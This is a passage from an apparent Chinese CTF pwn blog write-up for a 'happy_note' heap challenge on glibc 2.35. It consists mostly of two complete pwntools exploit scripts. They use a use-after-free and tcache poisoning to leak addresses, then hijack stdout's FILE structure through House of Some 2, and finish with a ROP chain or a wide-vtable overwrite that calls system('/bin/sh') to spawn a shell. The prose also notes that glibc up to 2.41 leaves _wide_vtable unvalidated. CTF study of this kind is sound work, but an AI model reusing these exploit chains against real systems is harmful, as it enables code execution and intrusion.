libc_sh = next(libc.search(b'/bin/sh'))

rop = flat([
    libc_ret,   # align to 16 bytes
    libc_pop_rdi, libc_sh,
    libc_system
], filler=b"\x00")
fp5 = read_template(rop_addr, len(rop), 0) # todo: read rop and return
r.send(fp5)

AUTOGDB and g.execute(f'b *{libc_ret}') and sleep(T)
r.send(rop)

r.interactive()
r.close()
```

## House of Some 2

题目有`puts`函数，所以也可以用`House of Some 2`来打

直接用[笔记vol.4](https://tover.xyz/p/PWN-Note-4-House-of-Some-2/#%E5%8F%82%E8%80%83Exp)的代码改一下就好

调的时候发现`libc6_2.35-0ubuntu3_amd64.so`没有`_IO_wfile_jumps_maybe_mmap`和`_IO_str_jumps`的符号，就不能直接通过`libc.symbols`去找

解决方法可以是打开`ida`（或者`gdb`应该也行？）找`__libc_IO_vtables`，虽然`ida`中也没有符号，但是我发现这些表放的顺序和我自己编的调试库是一样的，这里给一个我调试库的顺序

```c
00: _IO_helper_jumps
01: _IO_helper_jumps_0
02: _IO_cookie_jumps
03: _IO_proc_jumps
04: _IO_str_chk_jumps
05: _IO_wstrn_jumps
06: _IO_wstr_jumps
07: _IO_wfile_jumps_maybe_mmap	<=
08: _IO_wfile_jumps_mmap
09: __GI__IO_wfile_jumps
10: _IO_wmem_jumps
11: _IO_mem_jumps
12: _IO_strn_jumps
13: _IO_obstack_jumps
14: _IO_file_jumps_maybe_mmap
15: _IO_file_jumps_mmap
16: __GI__IO_file_jumps
17: _IO_str_jumps				<=
```

于是按住顺序去找就好了

PS：@CSOME 的代码里面好像有个自动化找的，可以看看

参考代码：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'  # for flat
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./happy_note', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28681)

def add(idx, size, mode=1):
    r.sendlineafter(b'>> ', b'1')
    r.sendlineafter(b'Note size:', str(size).encode())
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendlineafter(b'Choose a mode: [1] or [2]', str(mode).encode())
    sleep(T)

def delete(idx):
    r.sendlineafter(b'>> ', b'2')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'>> ', b'3')
    r.sendlineafter(b'Which one do you want to show?', str(idx).encode())
    r.recvuntil(b'content: ')
    return r.recvline()[:-1]

def edit(idx, content):
    r.sendlineafter(b'>> ', b'4')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendafter(b'Edit your content:', content)
    sleep(T)

def uaf(idx):
    r.sendlineafter(b'>> ', b'666')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

AUTOGDB and g.execute('p "fastbin attack and uaf"') and sleep(T)
for i in range(7):
    add(i, 0x78)
add(11, 0x78)
for i in range(7):
    delete(i)
uaf(11)
AUTOGDB and g.execute('bins') and sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
heap_base = u64(show(11).ljust(8, b'\x00')) << 12
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr, pos):
    return (pos >> 12) ^ ptr

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for i in range(8):
    add(i, 0x200)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('set $chunk5=*(size_t*)$rebase(0x40c8)-0x10') and sleep(T)
AUTOGDB and g.execute('set $chunk4=*(size_t*)$rebase(0x40c0)-0x10') and sleep(T)
edit(5, b'\x00' * 0x190 + p64(0) + p64(0x81))   # chunk 6 => unsortedbin
                                                # fakechunk => heap_base + 0x1280
edit(4, b'\x00' * 0x190 + p64(0) + p64(0x81))   # todo: rewrite chunk5 => heap_base + 0x1070
delete(7)   # split top_chunk
for i in range(7):
    delete(i)
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)

edit(11, p64(PROTECT_PTR(heap_base + 0x1280, heap_base)))
add(10, 0x78)   # chunk10 == chunk11 (pointer)
AUTOGDB and g.execute('bins') and sleep(T)

add(9, 0x78)    # fake_chunk
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

edit(9, b'9' * 0x78)    # calloc => '9' * 0x78 + chunk6->bk
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)
if DEBUG:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0
    libc = ELF('libc-2.35-debug.so')
else:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0 - 0x39000
    libc = ELF('libc6_2.35-0ubuntu3_amd64.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "hijack stdout"') and sleep(T)
delete(10)
edit(11, p64(PROTECT_PTR(heap_base + 0x1070, heap_base)))
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
add(10, 0x78)   # chunk10 == chunk11 (pointer)
add(8, 0x78)    # fake_chunk

libc_stdout = libc.symbols['_IO_2_1_stdout_']
'''
'8' * 0x60
0      size
stdout tcache_key
'''
edit(8, b'8' * 0x60 + p64(0) + p64(0x211) + p64(PROTECT_PTR(libc_stdout - 0x10, heap_base+0x1000)))
AUTOGDB and g.execute('hexdump $chunk4 0x500') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

add(0, 0x200, 2)
add(1, 0x200, 2)    # stdout - 0x10 (e->key)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)

AUTOGDB and g.execute('p "house of some 2"') and sleep(T)
if DEBUG:
    libc_IO_wfile_jumps_maybe_mmap = libc.symbols['_IO_wfile_jumps_maybe_mmap']
    libc_IO_str_jumps = libc.symbols['_IO_str_jumps']
else:
    # not found
    libc_IO_wfile_jumps_maybe_mmap = libc_base + 0x215F40
    libc_IO_str_jumps = libc_base + 0x2166C0
libc_IO_default_xsputn = libc_IO_str_jumps + 0x38
libc_IO_default_xsgetn = libc_IO_str_jumps + 0x40

# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK => disable lock
    0x38: libc_stdout,                              # _IO_buf_base  => read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   => read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       => read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    => writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
payload1 = payload1  # stderr._unused2 and stderr.vtable
if DEBUG:
    AUTOGDB and g.execute('b fileops.c:667') and sleep(T)
else:
    #AUTOGDB and g.execute('b puts') and sleep(T)    # _IO_OVERFLOW in _IO_new_file_xsputn
    #AUTOGDB and g.execute(f'b *{hex(libc_base + 0x86078)}') and sleep(T)    # decide_maybe_mmap
    #AUTOGDB and g.execute(f'b *{hex(libc_base + 0x8ccb3)}') and sleep(T)    # read in _IO_file_underflow
    #AUTOGDB and g.execute(f'b *{hex(libc_base + 0x8ba34)}') and sleep(T)    # _IO_SYSSTAT
    AUTOGDB and g.execute(f'b *{hex(libc_base + 0x8cd01)}') and sleep(T)    # ret
    libc_pop_rdi = libc_base + 0x2a3e5
    libc_ret = libc_base + 0x29cd6
edit(1, p64(0)*2 + payload1)

libc_system = libc.symbols['system']
libc_sh = next(libc.search(b'/bin/sh'))

offset_retn = 0xc8  # retn of _IO_file_underflow_maybe_mmap
rop = [
    libc_ret,   # align to 16 bytes
    libc_pop_rdi, libc_sh,
    libc_system
]
# 0x1c8 => _IO_FILE_plus + _IO_wide_data
rdx = offset_retn + 0x1c8   # real House of Some 2

# mempcpy(stdio->_IO_write_ptr, &st, stdout->_IO_buf_end - stdout->_IO_buf_base)
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload2 = flat({
    0x08: libc_stdout,                          # _IO_read_ptr  => readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x28: libc_stdout - rdx,                    # _IO_write_ptr => memcpy dest
    0x30: libc_stdout,                          # _IO_write_end => memcpy n = rdx
    0x38: libc_stdout - rdx + offset_retn,      # _IO_buf_base  => read buf
    0x40: libc_stdout + 0x1c8,                  # _IO_buf_end   => memcpy n and read nbytes,
                                                #                  size of stack + stdout(_IO_FILE_plus + _IO_wide_data)
    0x70: 0,                                    # _fileno       => read fd, stdin
    0xa0: libc_stdout + 0xe0,                   # _wide_data    => libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xd8: libc_IO_default_xsputn - 0x90,        # vtable,  0x90 => offset of __stat in _IO_jump_t
    0xe0: {
        0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
    }
}, filler=b"\x00")
r.send(payload2)

# mempcpy(&st, stdio->_IO_read_ptr, stdout->_IO_buf_end - stdout->_IO_buf_base)
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload3 = flat({
    #0x00: 0xdeadbeaf,                               # retn
    0x00: rop,                                      # retn
    rdx - offset_retn: {
        0x08: libc_stdout - rdx,                    # _IO_read_ptr  => memcpy src
        0x10: libc_stdout,                          # _IO_read_end  => memcpy n = rdx
        0xa0: libc_stdout + 0xe0,                   # _wide_data    => libc_stdout + 0xe0
        0xc0: 0,                                    # _mode < 0
        0xd8: libc_IO_default_xsgetn - 0x90,        # vtable,  0x90 => offset of __stat in _IO_jump_t
        0xe0: {
            0xe0: libc_IO_wfile_jumps_maybe_mmap    # _wide_data->_wide_vtable
        }
    }
}, filler=b"\x00")
r.send(payload3)

r.interactive()
r.close()
```

## 没有_wide_vtable检查的HoS2

目前为止的`libc-2.41`都还没给`_wide_vtable`加上`validate`检查

所以可以像[笔记vol.4](https://tover.xyz/p/PWN-Note-4-House-of-Some-2)那样打个偷懒的`House of Some 2`

参考代码：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'  # for flat
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./happy_note', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28956)

def add(idx, size, mode=1):
    r.sendlineafter(b'>> ', b'1')
    r.sendlineafter(b'Note size:', str(size).encode())
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendlineafter(b'Choose a mode: [1] or [2]', str(mode).encode())
    sleep(T)

def delete(idx):
    r.sendlineafter(b'>> ', b'2')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'>> ', b'3')
    r.sendlineafter(b'Which one do you want to show?', str(idx).encode())
    r.recvuntil(b'content: ')
    return r.recvline()[:-1]

def edit(idx, content):
    r.sendlineafter(b'>> ', b'4')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendafter(b'Edit your content:', content)
    sleep(T)

def uaf(idx):
    r.sendlineafter(b'>> ', b'666')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

AUTOGDB and g.execute('p "fastbin attack and uaf"') and sleep(T)
for i in range(7):
    add(i, 0x78)
add(11, 0x78)
for i in range(7):
    delete(i)
uaf(11)
AUTOGDB and g.execute('bins') and sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
heap_base = u64(show(11).ljust(8, b'\x00')) << 12
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr, pos):
    return (pos >> 12) ^ ptr

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for i in range(8):
    add(i, 0x200)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('set $chunk5=*(size_t*)$rebase(0x40c8)-0x10') and sleep(T)
AUTOGDB and g.execute('set $chunk4=*(size_t*)$rebase(0x40c0)-0x10') and sleep(T)
edit(5, b'\x00' * 0x190 + p64(0) + p64(0x81))   # chunk 6 => unsortedbin
                                                # fakechunk => heap_base + 0x1280
edit(4, b'\x00' * 0x190 + p64(0) + p64(0x81))   # todo: rewrite chunk5 => heap_base + 0x1070
delete(7)   # split top_chunk
for i in range(7):
    delete(i)
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)

edit(11, p64(PROTECT_PTR(heap_base + 0x1280, heap_base)))
add(10, 0x78)   # chunk10 == chunk11 (pointer)
AUTOGDB and g.execute('bins') and sleep(T)

add(9, 0x78)    # fake_chunk
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

edit(9, b'9' * 0x78)    # calloc => '9' * 0x78 + chunk6->bk
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)
if DEBUG:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0
    libc = ELF('libc-2.35-debug.so')
else:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0 - 0x39000
    libc = ELF('libc6_2.35-0ubuntu3_amd64.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "hijack stdout"') and sleep(T)
delete(10)
edit(11, p64(PROTECT_PTR(heap_base + 0x1070, heap_base)))
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
add(10, 0x78)   # chunk10 == chunk11 (pointer)
add(8, 0x78)    # fake_chunk

libc_stdout = libc.symbols['_IO_2_1_stdout_']
'''
'8' * 0x60
0      size
stdout tcache_key
'''
edit(8, b'8' * 0x60 + p64(0) + p64(0x211) + p64(PROTECT_PTR(libc_stdout - 0x10, heap_base+0x1000)))
AUTOGDB and g.execute('hexdump $chunk4 0x500') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

add(0, 0x200, 2)
add(1, 0x200, 2)    # stdout - 0x10 (e->key)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)

AUTOGDB and g.execute('p "house of some 2"') and sleep(T)
if DEBUG:
    libc_IO_wfile_jumps_maybe_mmap = libc.symbols['_IO_wfile_jumps_maybe_mmap']
else:
    # not found
    libc_IO_wfile_jumps_maybe_mmap = libc_base + 0x215F40

# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK => disable lock
    0x38: libc_stdout,                              # _IO_buf_base  => read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   => read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       => read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    => writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
payload1 = payload1  # stderr._unused2 and stderr.vtable
if DEBUG:
    AUTOGDB and g.execute('b fileops.c:667') and sleep(T)

libc_system = libc.symbols['system']
edit(1, p64(0) + p64(libc_system) + payload1)

payload2 = flat({
    0x00: u64(b'/bin/sh\x00'),
    0x08: libc_stdout,                          # _IO_read_ptr  > readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x38: libc_stdout,
    0x40: libc_stdout,                          # _IO_buf_end   > read n = 0,
    0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xe0: {
        0xe0: libc_stdout - 0x8 - 0x20          # _wide_vtable  > _IO_WUNDERFLOW -> system
    }
}, filler=b"\x00")
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x8dfa8)}') and sleep(T)   # system
r.send(payload2)

r.interactive()
r.close()
```

# 历史笔记

- [PWN学习笔记vol.0 —— 复健与HNCTF 2022 WEEK4的ez_uaf](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)
- [PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/)
- [PWN学习笔记vol.2 —— Off by one、Unlink和巅峰极客 2022的smallcontainer](https://tover.xyz/p/PWN-Note-2-Off-by-One-and-Unlink/)
- [PWN学习笔记vol.3 —— Libc-2.34的Tcache机制和_IO_FILE](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/)
- [PWN学习笔记vol.4 —— House of Some 2](https://tover.xyz/p/PWN-Note-4-House-of-Some-2/)
